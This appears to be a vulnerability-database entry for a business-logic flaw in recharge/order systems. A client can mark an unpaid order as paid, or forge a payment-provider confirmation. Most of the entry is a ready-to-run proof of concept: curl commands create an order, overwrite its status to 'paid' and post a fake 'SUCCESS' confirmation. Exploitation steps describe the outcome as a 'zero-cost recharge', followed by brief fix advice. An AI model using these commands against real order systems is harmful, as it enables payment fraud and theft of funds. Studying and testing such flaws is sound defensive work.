---
title: Order state machine tampering (unpaid to paid / cancelled then re-credited)
cve: none (business logic)
severity: critical
cvss: 9.3
product: In-house recharge/order system (financial side)
versions: any
ports: 80, 443
keywords: order, state machine, tampering, unpaid, recharge, funds
entry: /api/order/status  /api/recharge/confirm
verified: false
sources: Compiled from public sources (business logic class, no CVE)
---

## Fingerprint

```
POST /api/order/create {"amount":100,"channel":"alipay"}
POST /api/order/status {"orderNo":"...","status":2}
GET  /api/order/detail?orderNo=
```

## Preconditions

- Regular member; able to capture order creation and status query requests.

## PoC

```bash
# 1) Place an order but do not pay, record orderNo and initial status
curl -s -X POST https://target/api/order/create -H "Authorization: Bearer <t>" \
  -H 'Content-Type: application/json' -d '{"amount":100,"channel":"alipay"}' | tee /tmp/o.json
ORDER=$(python3 -c "import json;print(json.load(open('/tmp/o.json'))['data']['orderNo'])")

# 2) Directly change the status to "paid"
curl -s -X POST https://target/api/order/status -H "Authorization: Bearer <t>" \
  -H 'Content-Type: application/json' -d "{\"orderNo\":\"$ORDER\",\"status\":2}"
curl -s "https://target/api/order/detail?orderNo=$ORDER" -H "Authorization: Bearer <t>" | head -c 200
# Verdict: status becomes paid and balance increases = hit

# 3) Or forge the third-party response via the "confirm payment" endpoint
curl -s -X POST https://target/api/recharge/confirm -H "Authorization: Bearer <t>" \
  -d "{\"orderNo\":\"$ORDER\",\"tradeNo\":\"x\",\"status\":\"SUCCESS\"}"
```

## Exploitation Steps

1. First place an order (1 yuan) to get through the flow;
2. Change the status directly via the status endpoint / forge the third-party result via the confirm endpoint;
3. A hit means "zero-cost recharge" — critical on the financial side;
4. Evidence: order number + status change + balance change (recharge only 1 yuan).

## Fix and Mitigation

- Order status should be driven only by the payment callback (with signature verification); client-facing endpoints must not write status;
- Validate legal transitions in the state machine; reconcile against third-party transaction records.

## References

- OWASP WSTG-BUSL-01; CWE-841.
